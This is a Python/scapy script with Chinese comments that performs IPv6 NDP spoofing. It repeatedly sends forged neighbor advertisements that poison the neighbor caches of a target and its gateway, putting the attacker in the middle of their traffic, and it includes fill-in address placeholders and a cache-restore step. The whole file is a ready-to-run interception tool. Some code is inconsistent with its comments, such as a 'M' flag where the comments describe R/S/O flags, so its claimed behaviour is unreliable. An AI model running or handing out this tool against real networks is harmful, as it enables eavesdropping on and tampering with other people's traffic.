from scapy.all import Ether, IPv6, ICMPv6ND_NA, ICMPv6NDOptDstLLAddr, sendp
import time
import sys

def ndp_spoof(target_ipv6, target_mac, gateway_ipv6, gateway_mac, iface):
    """
    持续发送伪造的IPv6 NDP邻居通告包，实现NDP欺骗
    :param target_ipv6: 目标设备IPv6地址（如fe80::xxxx）
    :param target_mac: 目标设备MAC地址
    :param gateway_ipv6: 网关IPv6地址（如fe80::1）
    :param gateway_mac: 网关MAC地址
    :param iface: 网卡名（Linux：wlan0/eth0；Windows：Wi-Fi/以太网）
    """
    # 1. 构造欺骗目标的NDP包：告诉目标“网关IPv6对应的MAC是攻击者MAC”
    # 邻居通告（NA）核心字段：type=136（NA包）、target=网关IPv6、R/S/O标志位设为1（强制更新缓存）
    spoof_target_na = ICMPv6ND_NA(
        type=136,        # ICMPv6类型136=邻居通告(NA)，135=邻居请求(NS)
        code=0,
        flags="M",       # M=1：强制目标更新邻居缓存（覆盖原有记录）
        target=gateway_ipv6  # 通告的目标IPv6（网关IPv6）
    )
    # 附加选项：目标链路层地址（伪造为攻击者MAC，scapy自动取本机MAC）
    spoof_target_opt = ICMPv6NDOptDstLLAddr(lladdr=None)  # None=本机MAC
    # 封装IPv6层（源地址可伪造为网关，增强欺骗性）
    spoof_target_ipv6 = IPv6(src=gateway_ipv6, dst=target_ipv6)
    # 封装以太网层（目标MAC为受害者）
    spoof_target_ether = Ether(dst=target_mac) / spoof_target_ipv6 / spoof_target_na / spoof_target_opt

    # 2. 构造欺骗网关的NDP包：告诉网关“目标IPv6对应的MAC是攻击者MAC”
    spoof_gateway_na = ICMPv6ND_NA(
        type=136,
        code=0,
        flags="M",
        target=target_ipv6  # 通告的目标IPv6（受害者IPv6）
    )
    spoof_gateway_opt = ICMPv6NDOptDstLLAddr(lladdr=None)
    spoof_gateway_ipv6 = IPv6(src=target_ipv6, dst=gateway_ipv6)
    spoof_gateway_ether = Ether(dst=gateway_mac) / spoof_gateway_ipv6 / spoof_gateway_na / spoof_gateway_opt

    print(f"✅ 开始IPv6 NDP欺骗：")
    print(f"   - 欺骗目标 {target_ipv6}：{gateway_ipv6} → 攻击者MAC")
    print(f"   - 欺骗网关 {gateway_ipv6}：{target_ipv6} → 攻击者MAC")
    print(f"   - 按Ctrl+C停止欺骗\n")

    try:
        # 持续发送伪造NA包（每2秒1次，防止邻居缓存过期）
        while True:
            sendp(spoof_target_ether, iface=iface, verbose=0)
            sendp(spoof_gateway_ether, iface=iface, verbose=0)
            time.sleep(2)
    except KeyboardInterrupt:
        # 停止欺骗后，发送真实NA包恢复网络
        print("\n🛑 停止NDP欺骗，恢复网络...")
        
        # 恢复目标的邻居缓存：通告网关IPv6的真实MAC
        restore_target_na = ICMPv6ND_NA(type=136, code=0, flags="M", target=gateway_ipv6)
        restore_target_opt = ICMPv6NDOptDstLLAddr(lladdr=gateway_mac)
        restore_target_ether = Ether(dst=target_mac) / IPv6(src=gateway_ipv6, dst=target_ipv6) / restore_target_na / restore_target_opt
        sendp(restore_target_ether, iface=iface, verbose=0)

        # 恢复网关的邻居缓存：通告目标IPv6的真实MAC
        restore_gateway_na = ICMPv6ND_NA(type=136, code=0, flags="M", target=target_ipv6)
        restore_gateway_opt = ICMPv6NDOptDstLLAddr(lladdr=target_mac)
        restore_gateway_ether = Ether(dst=gateway_mac) / IPv6(src=target_ipv6, dst=gateway_ipv6) / restore_gateway_na / restore_gateway_opt
        sendp(restore_gateway_ether, iface=iface, verbose=0)
        
        print("✅ IPv6网络已恢复正常！")

if __name__ == "__main__":
    # ========== 替换成你自己的IPv6/MAC信息 ==========
    TARGET_IPV6 = "fe80::e2bf:3cff:fe08:5d51"  # 目标设备IPv6（链路本地地址，带%网卡名也可）
    TARGET_MAC = "0e:bf:3c:08:5d:51"           # 目标设备MAC
    GATEWAY_IPV6 = "fe80::b404:21ff:feae:1e54" # 网关IPv6（通常是fe80::1或路由器链路本地地址）
    GATEWAY_MAC = "b4:04:21:ae:1e:54"          # 网关MAC
    IFACE = "Wi-Fi"                            # Linux：wlan0/eth0；Windows：Wi-Fi/以太网
    # ==============================================

    # 执行要求：Windows需管理员权限，Linux需sudo，且网卡需开启IPv6
    ndp_spoof(TARGET_IPV6, TARGET_MAC, GATEWAY_IPV6, GATEWAY_MAC, IFACE)